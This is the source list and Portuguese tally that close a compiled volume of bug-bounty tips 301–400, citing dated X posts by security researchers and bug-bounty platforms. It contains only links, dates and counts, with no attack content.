- **321.** [@therceman — 13/06/2023 — post](https://x.com/therceman/status/1668569130818064385) — 13/06/2023 07:40 (America/Fortaleza)
- **322.** [@therceman — 12/06/2023 — post](https://x.com/therceman/status/1668327778536787968) — 12/06/2023 15:41 (America/Fortaleza)
- **323.** [@therceman — 09/06/2023 — post](https://x.com/therceman/status/1667214811032109061) — 09/06/2023 13:59 (America/Fortaleza)
- **324.** [@therceman — 07/06/2023 — post](https://x.com/therceman/status/1666492338716262400) — 07/06/2023 14:08 (America/Fortaleza)
- **325.** [@therceman — 13/05/2023 — post](https://x.com/therceman/status/1657311979197939715) — 13/05/2023 06:09 (America/Fortaleza)
- **326.** [@therceman — 29/01/2023 — post](https://x.com/therceman/status/1619689011701850113) — 29/01/2023 10:28 (America/Fortaleza)
- **327.** [@therceman — 03/01/2023 — post](https://x.com/therceman/status/1610160139486793729) — 03/01/2023 03:24 (America/Fortaleza)
- **328.** [@therceman — 02/01/2023 — post](https://x.com/therceman/status/1609861503007563777) — 02/01/2023 07:37 (America/Fortaleza)
- **329.** [@therceman — 21/08/2022 — post](https://x.com/therceman/status/1561379694930526210) — 21/08/2022 12:48 (America/Fortaleza)
- **330.** [@therceman — 02/07/2022 — post](https://x.com/therceman/status/1543266957012729866) — 02/07/2022 13:14 (America/Fortaleza)
- **331.** [@therceman — 16/03/2023 — post](https://x.com/therceman/status/1636412045829738497) — 16/03/2023 14:00 (America/Fortaleza)
- **332.** [@therceman — 31/05/2022 — post](https://x.com/therceman/status/1531736205569712129) — 31/05/2022 17:35 (America/Fortaleza)
- **333.** [@therceman — 31/05/2022 — post](https://x.com/therceman/status/1531700538370408450) — 31/05/2022 15:14 (America/Fortaleza)
- **334.** [@therceman — 01/06/2022 — post](https://x.com/therceman/status/1532083932275023874) — 01/06/2022 16:37 (America/Fortaleza)
- **335.** [@Rhynorater — 15/11/2022 — post](https://x.com/Rhynorater/status/1592626153067798528) — 15/11/2022 18:10 (America/Fortaleza)
- **336.** [@Rhynorater — 11/10/2022 — post](https://x.com/Rhynorater/status/1579862639122989058) — 11/10/2022 12:53 (America/Fortaleza)
- **337.** [@Rhynorater — 10/10/2022 — post](https://x.com/Rhynorater/status/1579499232742232065) — 10/10/2022 12:48 (America/Fortaleza)
- **338.** [@Rhynorater — 10/10/2022 — post](https://x.com/Rhynorater/status/1579499223523155968) — 10/10/2022 12:48 (America/Fortaleza)
- **339.** [@Rhynorater — 25/10/2023 — post](https://x.com/Rhynorater/status/1717147918975582291) — 25/10/2023 08:55 (America/Fortaleza)
- **340.** [@Rhynorater — 17/05/2024 — post](https://x.com/Rhynorater/status/1791649271592169524) — 17/05/2024 22:57 (America/Fortaleza)
- **341.** [@Rhynorater — 06/05/2022 — post](https://x.com/Rhynorater/status/1522684818110226437) — 06/05/2022 18:08 (America/Fortaleza)
- **342.** [@Rhynorater — 18/08/2022 — post](https://x.com/Rhynorater/status/1560296865320640512) — 18/08/2022 13:05 (America/Fortaleza)
- **343.** [@NahamSec — 05/06/2017 — post](https://x.com/NahamSec/status/871792412754145280) — 05/06/2017 15:14 (America/Fortaleza)
- **344.** [@NahamSec — 04/11/2019 — post](https://x.com/NahamSec/status/1191410701220212736) — 04/11/2019 14:43 (America/Fortaleza)
- **345.** [@intigriti — 30/10/2026 — post](https://x.com/intigriti/status/2116109620150256021) — 30/10/2026 07:07 (America/Fortaleza)
- **346.** [@4osp3l — 16/11/2024 — post](https://x.com/4osp3l/status/1857757307305652731) — 16/11/2024 09:07 (America/Fortaleza)
- **347.** [@theXSSrat — 19/10/2026 — post](https://x.com/theXSSrat/status/2112081517094596857) — 19/10/2026 04:20 (America/Fortaleza)
- **348.** [@InsiderPhD — 12/02/2022 — post](https://x.com/InsiderPhD/status/1492662273051172867) — 12/02/2022 21:49 (America/Fortaleza)
- **349.** [@InsiderPhD — 22/11/2023 — post](https://x.com/InsiderPhD/status/1727458982799790513) — 22/11/2023 19:48 (America/Fortaleza)
- **350.** [@InsiderPhD — 01/07/2024 — post](https://x.com/InsiderPhD/status/1807884986382799208) — 01/07/2024 18:12 (America/Fortaleza)
- **351.** [@InsiderPhD — 11/11/2022 — post](https://x.com/InsiderPhD/status/1591041260084953090) — 11/11/2022 09:12 (America/Fortaleza)
- **352.** [@InsiderPhD — 12/05/2022 — post](https://x.com/InsiderPhD/status/1524664884352503808) — 12/05/2022 05:16 (America/Fortaleza)
- **353.** [@InsiderPhD — 23/12/2022 — post](https://x.com/InsiderPhD/status/1606236941908774912) — 23/12/2022 07:35 (America/Fortaleza)
- **354.** [@filedescriptor — 05/10/2020 — post](https://x.com/filedescriptor/status/1313053417753899008) — 05/10/2020 06:48 (America/Fortaleza)
- **355.** [@stokfredrik — 16/05/2019 — post](https://x.com/stokfredrik/status/1128938252189294592) — 16/05/2019 05:20 (America/Fortaleza)
- **356.** [@stokfredrik — 28/12/2021 — post](https://x.com/stokfredrik/status/1475887015262629893) — 28/12/2021 14:50 (America/Fortaleza)
- **357.** [@stokfredrik — 14/01/2021 — post](https://x.com/stokfredrik/status/1349652017619341313) — 14/01/2021 06:38 (America/Fortaleza)
- **358.** [@Yassineaboukir — 08/09/2021 — post](https://x.com/Yassineaboukir/status/1435629578693775363) — 08/09/2021 12:42 (America/Fortaleza)
- **359.** [@Yassineaboukir — 15/02/2019 — post](https://x.com/Yassineaboukir/status/1096457385969967105) — 15/02/2019 14:13 (America/Fortaleza)
- **360.** [@TakSec — 09/01/2023 — post](https://x.com/TakSec/status/1612497976957763584) — 09/01/2023 14:14 (America/Fortaleza)
- **361.** [@TakSec — 30/01/2023 — post](https://x.com/TakSec/status/1620103605767536643) — 30/01/2023 13:56 (America/Fortaleza)
- **362.** [@TakSec — 21/12/2023 — post](https://x.com/TakSec/status/1737891614918607182) — 21/12/2023 14:43 (America/Fortaleza)
- **363.** [@TakSec — 26/06/2023 — post](https://x.com/TakSec/status/1673405935539335169) — 26/06/2023 16:00 (America/Fortaleza)
- **364.** [@Jhaddix — 03/07/2022 — post](https://x.com/Jhaddix/status/1543767596725518337) — 03/07/2022 22:24 (America/Fortaleza)
- **365.** [@0xw2w — 20/10/2019 — post](https://x.com/0xw2w/status/1185907446738493441) — 20/10/2019 10:15 (America/Fortaleza)
- **366.** [@YogoshaOfficial — 03/06/2019 — post](https://x.com/YogoshaOfficial/status/1135476559371018240) — 03/06/2019 06:21 (America/Fortaleza)
- **367.** [@intigriti — 01/03/2019 — post](https://x.com/intigriti/status/1101509684614320130) — 01/03/2019 12:49 (America/Fortaleza)
- **368.** [@intigriti — 24/10/2026 — post](https://x.com/intigriti/status/2113919430597955656) — 24/10/2026 06:04 (America/Fortaleza)
- **369.** [@Bugcrowd — 02/05/2025 — post](https://x.com/Bugcrowd/status/1918365435709243718) — 02/05/2025 15:02 (America/Fortaleza)
- **370.** [@Bugcrowd — 03/07/2025 — post](https://x.com/Bugcrowd/status/1940749908908097977) — 03/07/2025 09:30 (America/Fortaleza)
- **371.** [@Harshva97597668 — 05/11/2026 — post](https://x.com/Harshva97597668/status/2118182155016892861) — 05/11/2026 00:22 (America/Fortaleza)
- **372.** [@therceman — 14/01/2023 — post](https://x.com/therceman/status/1614155478027599872) — 14/01/2023 04:00 (America/Fortaleza)
- **373.** [@therceman — 08/11/2022 — post](https://x.com/therceman/status/1589860824033943552) — 08/11/2022 03:02 (America/Fortaleza)
- **374.** [@TakSec — 31/03/2023 — post](https://x.com/TakSec/status/1641837345845710852) — 31/03/2023 13:18 (America/Fortaleza)
- **375.** [@TakSec — 04/08/2023 — post](https://x.com/TakSec/status/1687501532261167104) — 04/08/2023 13:31 (America/Fortaleza)
- **376.** [@TakSec — 12/02/2023 — post](https://x.com/TakSec/status/1624843809480937472) — 12/02/2023 15:52 (America/Fortaleza)
- **377.** [@TakSec — 02/08/2023 — post](https://x.com/TakSec/status/1686764591660081152) — 02/08/2023 12:43 (America/Fortaleza)
- **378.** [@TakSec — 01/08/2023 — post](https://x.com/TakSec/status/1686407799771947009) — 01/08/2023 13:05 (America/Fortaleza)
- **379.** [@TakSec — 03/08/2023 — post](https://x.com/TakSec/status/1687127998737403905) — 03/08/2023 12:47 (America/Fortaleza)
- **380.** [@TakSec — 16/09/2025 — post](https://x.com/TakSec/status/1967981244555383250) — 16/09/2025 12:57 (America/Fortaleza)
- **381.** [@TakSec — 29/07/2023 — post](https://x.com/TakSec/status/1685360060481040386) — 29/07/2023 15:42 (America/Fortaleza)
- **382.** [@TakSec — 29/01/2023 — post](https://x.com/TakSec/status/1619785014140616705) — 29/01/2023 16:50 (America/Fortaleza)
- **383.** [@TakSec — 13/01/2023 — post](https://x.com/TakSec/status/1613989547284762624) — 13/01/2023 17:01 (America/Fortaleza)
- **384.** [@TakSec — 21/12/2022 — post](https://x.com/TakSec/status/1605610328607186944) — 21/12/2022 14:05 (America/Fortaleza)
- **385.** [@TakSec — 03/02/2020 — post](https://x.com/TakSec/status/1224409909657141248) — 03/02/2020 16:10 (America/Fortaleza)
- **386.** [@NinadMishra5 — 12/07/2023 — post](https://x.com/NinadMishra5/status/1679260094104580098) — 12/07/2023 19:43 (America/Fortaleza)
- **387.** [@goodboyaitch — 18/10/2026 — post](https://x.com/goodboyaitch/status/2111904542157607281) — 18/10/2026 16:37 (America/Fortaleza)
- **388.** [@m359ah — 29/03/2026 — post](https://x.com/m359ah/status/2038218354549289199) — 29/03/2026 08:34 (America/Fortaleza)
- **389.** [@Bugcrowd — 17/07/2025 — post](https://x.com/Bugcrowd/status/1945891737190138305) — 17/07/2025 14:01 (America/Fortaleza)
- **390.** [@therceman — 13/10/2022 — post](https://x.com/therceman/status/1580649662343938048) — 13/10/2022 17:00 (America/Fortaleza)
- **391.** [@therceman — 14/07/2022 — post](https://x.com/therceman/status/1547624860901203970) — 14/07/2022 13:51 (America/Fortaleza)
- **392.** [@therceman — 11/07/2022 — post](https://x.com/therceman/status/1546593374085447681) — 11/07/2022 17:32 (America/Fortaleza)
- **393.** [@Hacker0x01 — 16/09/2019 — post](https://x.com/Hacker0x01/status/1173698467803254784) — 16/09/2019 17:41 (America/Fortaleza)
- **394.** [@TakSec — 19/07/2023 — post](https://x.com/TakSec/status/1681499105984643072) — 19/07/2023 00:00 (America/Fortaleza)
- **395.** [@TakSec — 26/07/2023 — post](https://x.com/TakSec/status/1684237580181839872) — 26/07/2023 13:21 (America/Fortaleza)
- **396.** [@InsiderPhD — 28/06/2020 — post](https://x.com/InsiderPhD/status/1277268377833177090) — 28/06/2020 12:51 (America/Fortaleza)
- **397.** [@intigriti — 02/11/2026 — post](https://x.com/intigriti/status/2117231386625229299) — 02/11/2026 09:24 (America/Fortaleza)
- **398.** [@ahmtbrt07 — 10/05/2025 — post](https://x.com/ahmtbrt07/status/1921266154296771065) — 10/05/2025 15:08 (America/Fortaleza)
- **399.** [@Bugcrowd — 11/01/2023 — post](https://x.com/Bugcrowd/status/1613199577762373632) — 11/01/2023 12:42 (America/Fortaleza)
- **400.** [@securinti — 24/11/2021 — post](https://x.com/securinti/status/1463430850557759488) — 24/11/2021 05:54 (America/Fortaleza)

---

## Contagem das fontes deste volume

- Dicas: **100** (301–400)
- Posts únicos do X citados: **100**
- Autores únicos citados: **22**
- Fichas com reuso transparente de um post já citado neste volume: nenhuma
- Autores (ordem alfabética): @0xw2w, @4osp3l, @ahmtbrt07, @Bugcrowd, @filedescriptor, @goodboyaitch, @Hacker0x01, @Harshva97597668, @InsiderPhD, @intigriti, @Jhaddix, @m359ah, @NahamSec, @NinadMishra5, @Rhynorater, @securinti, @stokfredrik, @TakSec, @therceman, @theXSSrat, @Yassineaboukir, @YogoshaOfficial

Fim do volume 301–400. Total acumulado validado: 400/1000 (100 originais + 100 no volume 101–200 + 100 no 201–300 + 100 neste). Faltam 600 para o pedido de +900. Produzido em 8 de novembro de 2026 (America/Fortaleza) a partir de leituras públicas no X, sem publicar, curtir, seguir ou contatar nenhuma conta.
